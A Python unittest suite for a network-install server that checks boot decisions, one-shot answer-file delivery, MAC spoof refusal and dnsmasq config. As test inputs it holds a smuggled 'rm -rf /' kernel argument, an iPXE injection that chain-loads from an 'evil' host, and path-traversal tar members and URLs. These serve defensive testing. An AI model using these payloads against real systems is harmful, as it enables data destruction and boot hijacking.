"""horcrux-netinstall: safe default (local boot unless armed), one-shot arm with expiry, DMI match, token bound to the booting
address, answer wiped after delivery, LAN-only, proxyDHCP-only dnsmasq config, ISO cmdline, ELF/cpio helpers. No root, no network."""
import hashlib
import http.client
import io
import json
import os
import ssl
import struct
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import unittest
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "files"))
import horcrux_netinstall as NI  # noqa: E402

GR = {"hostname": "laptop1", "edition": "gnome-light",
      "match": {"dmi": {"sys_vendor": "LENOVO", "product_name": "20XY", "product_serial": "PW0TEST0"}, "macs": ["02:00:00:00:00:01"]},
      "boot": {"kernel_args": "console=ttyS0,115200n8"}}
MM = {"hostname": "tablet", "edition": "xfce", "match": {"dmi": {"sys_vendor": "Microsoft Corporation", "product_name": "Surface Pro",
                                                                  "product_serial": "SN1"}}}
ANSWER = b'''[global]
hostname = "laptop1"
[match]
dmi = { sys_vendor = "LENOVO", product_name = "20XY", product_serial = "PW0TEST0" }
[disk]
filesystem = "zfs"
passphrase = "correct horse battery staple"
[profile]
source = "/run/netinstall/bundle.tar"
'''
GRUB = '''menuentry "Horcrux - Graphical install" --hotkey=1 {
    linux /boot/vmlinuz root=live:LABEL=HORCRUX_LIVE rd.live.image rd.live.overlay.overlayfs=1 rootfstype=auto ro quiet loglevel=3  horcrux.installer=gui
    initrd /boot/initramfs.img
}
menuentry "Horcrux - Automated install (answer file, ERASES the target disk)" --hotkey=4 {
    linux /boot/vmlinuz root=live:LABEL=HORCRUX_LIVE rd.live.image rd.live.overlay.overlayfs=1 rootfstype=auto ro quiet loglevel=3  horcrux.autoinstall=1
    initrd /boot/initramfs.img
}
'''


def toml_dump(m):
    out = [f'hostname = "{m["hostname"]}"', f'edition = "{m["edition"]}"', "[match]"]
    out.append("dmi = { " + ", ".join(f'{k} = "{v}"' for k, v in m["match"]["dmi"].items()) + " }")
    if m["match"].get("macs"):
        out.append("macs = [" + ", ".join(f'"{x}"' for x in m["match"]["macs"]) + "]")
    if m.get("boot"):
        out += ["[boot]", f'kernel_args = "{m["boot"]["kernel_args"]}"']
    return "\n".join(out) + "\n"


class Base(unittest.TestCase):
    def setUp(self):
        self.t = tempfile.mkdtemp()
        self.conf = dict(NI.DEFAULTS, listen_ip="127.0.0.1", lan_cidr="127.0.0.0/8", interface="lo0", http_port=0, https_port=0,
                         machines_dir=os.path.join(self.t, "machines"), data_dir=os.path.join(self.t, "data"),
                         log_dir=os.path.join(self.t, "log"), tls_dir=os.path.join(self.t, "tls"), banner_wait_s=5)
        os.makedirs(self.conf["machines_dir"])
        for n, m in (("laptop1", GR), ("tablet", MM)):
            with open(os.path.join(self.conf["machines_dir"], n + ".toml"), "w") as f:
                f.write(toml_dump(m))
        for ed in ("gnome-light", "xfce"):
            d = os.path.join(self.conf["data_dir"], "images", ed)
            os.makedirs(d)
            with open(os.path.join(d, "meta.json"), "w") as f:
                json.dump({"edition": ed, "cmdline": NI.auto_cmdline(GRUB), "squashfs_sha256": "ab" * 32, "squashfs_size": 1000}, f)
            for fn in NI.PUBLIC_FILES:
                with open(os.path.join(d, fn), "wb") as f:
                    f.write(b"X" * 10)
        self.ms = NI.load_machines(self.conf)

    def tearDown(self):
        import shutil
        shutil.rmtree(self.t, ignore_errors=True)

    def q(self, **kw):
        base = {"mfr": "LENOVO", "product": "20XY", "serial": "PW0TEST0", "uuid": "", "mac": "02:00:00:00:00:01", "ip": "127.0.0.5",
                "netmask": "255.255.255.0", "platform": "efi", "arch": "x86_64"}
        base.update(kw)
        return base

    def arm(self, ttl=None, answer=ANSWER, bundle=b"tar"):
        return NI.arm(self.conf, self.ms, "laptop1", answer, bundle, ttl, "test")

    def audit(self):
        with open(os.path.join(self.conf["log_dir"], "audit.log")) as f:
            return [json.loads(line) for line in f]


class Inventory(Base):
    def test_problems(self):
        self.assertEqual(NI.machine_problems(GR, "laptop1"), [])
        bad = dict(GR, match={"dmi": {"sys_vendor": "LENOVO", "product_name": "20XY"}})
        self.assertTrue(any("product_serial" in p for p in NI.machine_problems(bad)))           # model alone matches every unit
        bad = dict(GR, match={"dmi": {"board_serial": "x"}, "macs": ["02:00:00:00:00:01"]})
        self.assertTrue(any("cannot be reported" in p for p in NI.machine_problems(bad)))
        bad = dict(GR, boot={"kernel_args": "x; rm -rf /"})
        self.assertTrue(NI.machine_problems(bad))
        self.assertTrue(NI.machine_problems(dict(GR, hostname="Bad Name")))

    def test_match_case_space_uuid(self):
        rule = {"dmi": {"sys_vendor": "lenovo ", "product_uuid": "12345678-AAAA-bbbb-cccc-000000000001"}}
        self.assertTrue(NI.dmi_match(rule, {"sys_vendor": "LENOVO", "product_uuid": "12345678aaaabbbbcccc000000000001"}))
        self.assertFalse(NI.dmi_match(rule, {"sys_vendor": "LENOVO", "product_uuid": ""}))

    def test_find_unique(self):
        self.assertEqual(NI.find_machine(self.ms, NI.ident_from_query(self.q()))[0], "laptop1")
        self.assertIsNone(NI.find_machine(self.ms, NI.ident_from_query(self.q(serial="OTHER")))[0])


class SafeDefault(Base):
    def test_unknown_machine_boots_local(self):
        s, d = NI.boot_decision(self.conf, self.ms, self.q(mfr="Dell Inc.", product="Latitude 7490", serial="X"), "127.0.0.5")
        self.assertEqual(d["decision"], "local")
        self.assertIn("unknown", s)
        self.assertTrue(s.rstrip().endswith("exit"))
        self.assertNotIn("kernel ", s)

    def test_not_armed_boots_local(self):
        s, d = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5")
        self.assertEqual((d["decision"], d["why"]), ("local", "not-armed"))
        self.assertIn("Machine : laptop1", s)
        self.assertIn("not armed", s)
        self.assertIn("in 5 s", s)
        self.assertNotIn("kernel ", s)

    def test_banner_text_is_inert(self):
        s, _ = NI.boot_decision(self.conf, self.ms, self.q(mfr="${root-path}; chain http://evil/x", product="a\nkernel b"), "1.2.3.4")
        for line in s.splitlines():
            self.assertFalse(line.startswith(("chain", "kernel")), line)
            if line.startswith("echo "):
                self.assertNotIn("$", line)
                self.assertNotIn(";", line)


class Armed(Base):
    def test_arm_install_once(self):
        self.arm()
        s, d = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5", "02:00:00:00:00:01")
        self.assertEqual(d["decision"], "install")
        self.assertIn("ARMED", s)
        self.assertIn("ERASE", s)
        self.assertIn("shim http://127.0.0.1:0/ni/v1/files/gnome-light/shimx64.efi", s)
        k = [l for l in s.splitlines() if l.startswith("kernel ")][0]
        for want in ("root=live:/run/initramfs/squashfs.img", "horcrux.autoinstall=1", "horcrux.answers=/run/netinstall/answer.toml",
                     "horcrux.netinstall.ip=127.0.0.5/24", "horcrux.netinstall.mac=02:00:00:00:00:01", "console=ttyS0,115200n8"):
            self.assertIn(want, k)
        self.assertNotIn("LABEL=", k)
        tok = k.split("horcrux.netinstall.token=")[1].split()[0]
        st = NI.read_state(self.conf, "laptop1")
        self.assertEqual(st["token_sha256"], hashlib.sha256(tok.encode()).hexdigest())
        self.assertNotIn(tok, json.dumps(st))
        self.assertNotIn(tok, open(os.path.join(self.conf["log_dir"], "audit.log")).read())
        # wrong address and wrong token are refused, the right one gets each file once
        with self.assertRaises(NI.NIError):
            NI.take_secret(self.conf, "laptop1", "answer", tok, "127.0.0.9")
        with self.assertRaises(NI.NIError):
            NI.take_secret(self.conf, "laptop1", "answer", tok + "x", "127.0.0.5")
        self.assertEqual(NI.take_secret(self.conf, "laptop1", "answer", tok, "127.0.0.5"), ANSWER)
        with self.assertRaises(NI.NIError):
            NI.take_secret(self.conf, "laptop1", "answer", tok, "127.0.0.5")
        self.assertTrue(NI.read_state(self.conf, "laptop1")["armed"])          # bundle still due
        self.assertEqual(NI.take_secret(self.conf, "laptop1", "bundle", tok, "127.0.0.5"), b"tar")
        st = NI.read_state(self.conf, "laptop1")
        self.assertFalse(st["armed"])
        self.assertEqual(st["stage"], "delivered")
        self.assertFalse(os.path.exists(os.path.join(self.conf["data_dir"], "secrets", "laptop1")))
        # one-shot: the next network boot of the same machine boots its disk
        s, d = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5")
        self.assertEqual(d["why"], "not-armed")

    def test_reboot_before_delivery_reissues_token(self):
        self.arm()
        s1, _ = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5")
        s2, d2 = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5")
        t1 = s1.split("token=")[1].split()[0]
        t2 = s2.split("token=")[1].split()[0]
        self.assertTrue(d2["reissued_token"])
        with self.assertRaises(NI.NIError):
            NI.take_secret(self.conf, "laptop1", "answer", t1, "127.0.0.5")
        self.assertEqual(NI.take_secret(self.conf, "laptop1", "answer", t2, "127.0.0.5"), ANSWER)

    def test_expiry_wipes(self):
        self.arm(ttl=60)
        st = NI.read_state(self.conf, "laptop1")
        st["expires"] = time.time() - 1
        NI.write_state(self.conf, "laptop1", st)
        self.assertEqual(NI.expire_sweep(self.conf), 1)
        self.assertFalse(NI.read_state(self.conf, "laptop1")["armed"])
        self.assertFalse(os.path.exists(os.path.join(self.conf["data_dir"], "secrets", "laptop1")))
        s, d = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5")
        self.assertEqual(d["decision"], "local")

    def test_disarm_wipes(self):
        self.arm()
        d = os.path.join(self.conf["data_dir"], "secrets", "laptop1")
        self.assertEqual(oct(os.stat(d).st_mode & 0o777), "0o700")
        self.assertEqual(oct(os.stat(os.path.join(d, "answer.toml")).st_mode & 0o777), "0o600")
        NI.disarm(self.conf, "laptop1", "test")
        self.assertFalse(os.path.exists(d))
        self.assertIn("answer.toml", [e for e in self.audit() if e["event"] == "disarm"][0]["wiped"])

    def test_mac_rules(self):
        self.arm()
        _, d = NI.boot_decision(self.conf, self.ms, self.q(mac="02:00:00:00:00:99"), "127.0.0.5", "02:00:00:00:00:99")
        self.assertEqual(d["why"], "mac-mismatch")
        _, d = NI.boot_decision(self.conf, self.ms, self.q(), "127.0.0.5", "02:00:00:00:00:77")
        self.assertEqual(d["why"], "mac-spoof")
        _, d = NI.boot_decision(self.conf, self.ms, self.q(ip="127.0.0.6"), "127.0.0.5")
        self.assertEqual(d["why"], "bad-request")
        self.assertTrue(NI.read_state(self.conf, "laptop1")["armed"])          # refusals do not consume the arm

    def test_arm_refusals(self):
        with self.assertRaises(NI.NIError):
            NI.arm(self.conf, self.ms, "nosuch", ANSWER)
        with self.assertRaises(NI.NIError):      # no [match]
            self.arm(answer=b'[global]\nhostname = "laptop1"\n')
        with self.assertRaises(NI.NIError):      # bundle but profile source elsewhere
            self.arm(answer=ANSWER.replace(b"/run/netinstall/bundle.tar", b"/run/answers-media/profile"))
        with self.assertRaises(NI.NIError):      # another machine's answer
            self.arm(answer=ANSWER.replace(b"PW0TEST0", b"OTHER"))
        with self.assertRaises(NI.NIError):
            self.arm(answer=ANSWER.replace(b'hostname = "laptop1"', b'hostname = "tablet"'))
        with self.assertRaises(NI.NIError):
            self.arm(ttl=10 ** 7)
        self.assertFalse(NI.read_state(self.conf, "laptop1").get("armed"))

    def test_bios_has_no_shim(self):
        self.arm()
        s, _ = NI.boot_decision(self.conf, self.ms, self.q(platform="pcbios"), "127.0.0.5")
        self.assertNotIn("shim ", s)
        self.assertIn("kernel ", s)


class Dnsmasq(Base):
    def test_proxy_only(self):
        t = NI.render_dnsmasq(dict(self.conf, lan_cidr="192.0.2.0/24", listen_ip="192.0.2.40", interface="eth0"))
        self.assertIn("dhcp-range=192.0.2.0,proxy,255.255.255.0", t)
        self.assertIn("port=0", t.splitlines())
        self.assertIn("shimx64.efi", t)
        for bad in ("dhcp-range=192.0.2.100,192.0.2.200", "port=53", "dhcp-authoritative", "dhcp-option=3,192.0.2.40"):
            with self.assertRaises(NI.NIError):
                NI.check_dnsmasq_text(t + bad + "\n")


class IsoBits(unittest.TestCase):
    def test_cmdline(self):
        c = NI.auto_cmdline(GRUB)
        self.assertTrue(c.startswith("root=live:/run/initramfs/squashfs.img "))
        self.assertIn("horcrux.autoinstall=1", c)
        self.assertNotIn("installer=gui", c)
        with self.assertRaises(NI.NIError):
            NI.auto_cmdline(GRUB.split("menuentry \"Horcrux - Automated")[0])

    def test_cpio_roundtrip(self):
        data = NI.cpio_newc([("usr/bin/x", 0o755, b"hello"), ("etc/y", 0o644, b"")])
        self.assertEqual(data, NI.cpio_newc([("etc/y", 0o644, b""), ("usr/bin/x", 0o755, b"hello")]))   # deterministic
        if subprocess.run(["sh", "-c", "command -v cpio"], capture_output=True).returncode == 0:
            with tempfile.TemporaryDirectory() as d:
                subprocess.run(["cpio", "-idm", "--quiet"], input=data, cwd=d, check=True)
                self.assertEqual(open(os.path.join(d, "usr/bin/x"), "rb").read(), b"hello")
                self.assertEqual(oct(os.stat(os.path.join(d, "usr/bin/x")).st_mode & 0o777), "0o755")

    def test_elf_needed(self):
        exe = sys.executable
        with open(os.path.realpath(exe), "rb") as f:
            n = NI.elf_needed(f.read())
        self.assertTrue(any(x.startswith("libc.so") for x in n), n)
        self.assertEqual(NI.elf_needed(b"#!/bin/sh\n"), [])

    def test_hook_syntax(self):
        subprocess.run(["bash", "-n", os.path.join(HERE, "..", "files", "netinstall-hook.sh")], check=True)


class HttpEndToEnd(Base):
    """the real servers on 127.0.0.1: boot script over HTTP, answer over TLS with the pinned CA, LAN-only refusal"""

    def setUp(self):
        super().setUp()
        if subprocess.run(["sh", "-c", "command -v openssl"], capture_output=True).returncode:
            self.skipTest("openssl missing")
        NI.init_tls(self.conf)
        self.arp = os.path.join(self.t, "arp")
        with open(self.arp, "w") as f:
            f.write("IP address HW type Flags HW address Mask Device\n127.0.0.1 0x1 0x2 02:00:00:00:00:01 * lo\n")
        self.s1, self.s2 = NI.make_servers(self.conf, self.arp)
        for s in (self.s1, self.s2):
            threading.Thread(target=s.serve_forever, daemon=True).start()
        self.p1, self.p2 = self.s1.server_address[1], self.s2.server_address[1]
        self.conf["http_port"], self.conf["https_port"] = self.p1, self.p2

    def tearDown(self):
        for s in (self.s1, self.s2):
            s.shutdown()
            s.server_close()
        super().tearDown()

    def get(self, path, secure=False, token=None):
        if secure:
            ctx = ssl.create_default_context(cafile=os.path.join(self.conf["tls_dir"], "ca.pem"))
            c = http.client.HTTPSConnection("127.0.0.1", self.p2, context=ctx, timeout=10)
        else:
            c = http.client.HTTPConnection("127.0.0.1", self.p1, timeout=10)
        c.request("GET", path, headers={"Authorization": "Bearer " + token} if token else {})
        r = c.getresponse()
        return r.status, r.read()

    def test_flow(self):
        q = urllib.parse.urlencode(self.q(ip="127.0.0.1"))
        st, body = self.get("/ni/v1/boot.ipxe?" + q)
        self.assertEqual(st, 200)
        self.assertIn(b"not armed", body)
        self.arm()
        st, body = self.get("/ni/v1/boot.ipxe?" + q)
        self.assertIn(b"ARMED", body)
        tok = body.decode().split("horcrux.netinstall.token=")[1].split()[0]
        self.assertEqual(self.get("/ni/v1/answer", token=tok)[0], 404)            # never over plain HTTP
        self.assertEqual(self.get("/ni/v1/answer", secure=True, token="nope")[0], 403)
        self.assertEqual(self.get("/ni/v1/answer", secure=True, token=tok), (200, ANSWER))
        self.assertEqual(self.get("/ni/v1/answer", secure=True, token=tok)[0], 403)
        self.assertEqual(self.get("/ni/v1/bundle", secure=True, token=tok), (200, b"tar"))
        self.assertEqual(self.get("/ni/v1/files/gnome-light/vmlinuz"), (200, b"X" * 10))
        self.assertEqual(self.get("/ni/v1/files/gnome-light/meta.json")[0], 404)
        self.assertEqual(self.get("/ni/v1/files/../secrets/answer.toml")[0], 404)
        st, body = self.get("/ni/v1/boot.ipxe?" + q)
        self.assertIn(b"not armed", body)
        ev = [e["event"] for e in self.audit()]
        self.assertEqual(ev.count("deliver"), 2)

    def test_mac_refusals_through_handler(self):
        """the right DMI from the wrong NIC: a clean refusal banner + audit 'why', never a server error, the arm survives"""
        self.arm()
        for arp_mac, q_mac, why in (("02:00:00:00:00:77", "02:00:00:00:00:77", "mac-mismatch"),
                                    ("02:00:00:00:00:77", "02:00:00:00:00:01", "mac-spoof")):
            with open(self.arp, "w") as f:
                f.write(f"IP address HW type Flags HW address Mask Device\n127.0.0.1 0x1 0x2 {arp_mac} * lo\n")
            st, body = self.get("/ni/v1/boot.ipxe?" + urllib.parse.urlencode(self.q(ip="127.0.0.1", mac=q_mac)))
            self.assertEqual(st, 200)
            self.assertIn(b"refused", body)
            self.assertNotIn(b"kernel ", body)
            last = self.audit()[-1]
            self.assertEqual((last["event"], last["why"]), ("boot", why))
        self.assertNotIn("error", [e["event"] for e in self.audit()])
        self.assertTrue(NI.read_state(self.conf, "laptop1")["armed"])

    def test_lan_only(self):
        self.conf["lan_cidr"] = "10.0.0.0/8"
        st, _ = self.get("/ni/v1/boot.ipxe?" + urllib.parse.urlencode(self.q()))
        self.assertEqual(st, 403)


class Packaging(unittest.TestCase):
    def test_release_key_copy(self):
        a = os.path.join(HERE, "..", "files", "keys", "release-signing.asc")
        b = os.path.join(HERE, "..", "..", "..", "..", "keys", "release-signing.asc")
        with open(a, "rb") as f, open(b, "rb") as g:
            self.assertEqual(f.read(), g.read(), "files/keys/release-signing.asc must equal keys/release-signing.asc")

    def test_stub_writer_copy(self):
        a = os.path.join(HERE, "..", "files", "write-stub.sh")
        b = os.path.join(HERE, "..", "..", "..", "..", "tools", "netinstall-stub", "write-stub.sh")
        with open(a, "rb") as f, open(b, "rb") as g:
            self.assertEqual(f.read(), g.read(), "files/write-stub.sh must equal tools/netinstall-stub/write-stub.sh")

    def test_ebuild_installs_every_file(self):
        import glob
        ebs = sorted(glob.glob(os.path.join(HERE, "..", "horcrux-netinstall-*.ebuild")))
        self.assertEqual(len(ebs), 1, ebs)
        with open(ebs[0]) as f:
            eb = f.read()
        for fn in os.listdir(os.path.join(HERE, "..", "files")):
            if fn not in ("keys", "__pycache__"):
                self.assertIn(fn, eb, f"files/{fn} is not installed by the ebuild")


class Payload(Base):
    """the boot payload as tools/netinstall-stub writes it (members "./name" under a "./" directory), and hostile members"""

    def mk(self, path, files, extra=None):
        sums = "".join(f"{hashlib.sha256(d).hexdigest()}  {n}\n" for n, d in files.items()).encode()
        with tarfile.open(path, "w") as t:
            ti = tarfile.TarInfo("./")
            ti.type = tarfile.DIRTYPE
            t.addfile(ti)
            for n, d in list(files.items()) + [("SHA256SUMS", sums)] + list((extra or {}).items()):
                ti = tarfile.TarInfo("./" + n)
                ti.size = len(d)
                t.addfile(ti, io.BytesIO(d))

    def test_stub_layout(self):
        files = {"shimx64.efi": b"s", "grubx64.efi": b"g", "undionly.kpxe": b"u", "horcrux-netinstall-stub.img": b"i"}
        p = os.path.join(self.t, "p.tar")
        self.mk(p, files)
        NI.install_boot_payload(self.conf, p)
        tftp = os.path.join(self.conf["data_dir"], "tftp")
        self.assertEqual(open(os.path.join(tftp, "undionly.0"), "rb").read(), b"u")
        self.assertEqual(open(os.path.join(tftp, "grubx64.efi"), "rb").read(), b"g")

    def test_refusals(self):
        p = os.path.join(self.t, "bad.tar")
        self.mk(p, {"shimx64.efi": b"s", "grubx64.efi": b"g", "undionly.kpxe": b"u"}, {"../x": b"x"})
        with self.assertRaises(NI.NIError):
            NI.install_boot_payload(self.conf, p)
        self.mk(p, {"shimx64.efi": b"s", "grubx64.efi": b"g"})
        with self.assertRaises(NI.NIError):
            NI.install_boot_payload(self.conf, p)


class TftpReach(Base):
    """dnsmasq drops to an unprivileged user: a 0700 data_dir made it refuse to start ('TFTP directory ... inaccessible')"""

    def test_modes(self):
        tftp = os.path.join(self.conf["data_dir"], "tftp")
        os.makedirs(tftp, exist_ok=True)
        with open(os.path.join(tftp, "shimx64.efi"), "w") as f:
            f.write("x")
        os.chmod(self.t, 0o711)      # the temp dir itself is 0700 by default
        os.chmod(self.conf["data_dir"], 0o700)
        os.chmod(tftp, 0o755)
        os.chmod(os.path.join(tftp, "shimx64.efi"), 0o644)
        self.assertTrue(any("not traversable" in p for p in NI.tftp_problems(self.conf)))
        os.chmod(self.conf["data_dir"], 0o711)
        self.assertEqual([p for p in NI.tftp_problems(self.conf) if not p.startswith(("/tmp ", "/tmp is"))
                          and self.t in p], [])
        os.chmod(os.path.join(tftp, "shimx64.efi"), 0o600)
        self.assertTrue(any("not readable" in p for p in NI.tftp_problems(self.conf)))


class ArmTar(unittest.TestCase):
    def test_tar(self):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode="w") as t:
            for n, d in (("answer.toml", b"a"), ("bundle.tar", b"b")):
                ti = tarfile.TarInfo(n)
                ti.size = len(d)
                t.addfile(ti, io.BytesIO(d))
        b.seek(0)
        self.assertEqual(NI._read_arm_tar(b), (b"a", b"b"))


if __name__ == "__main__":
    unittest.main()
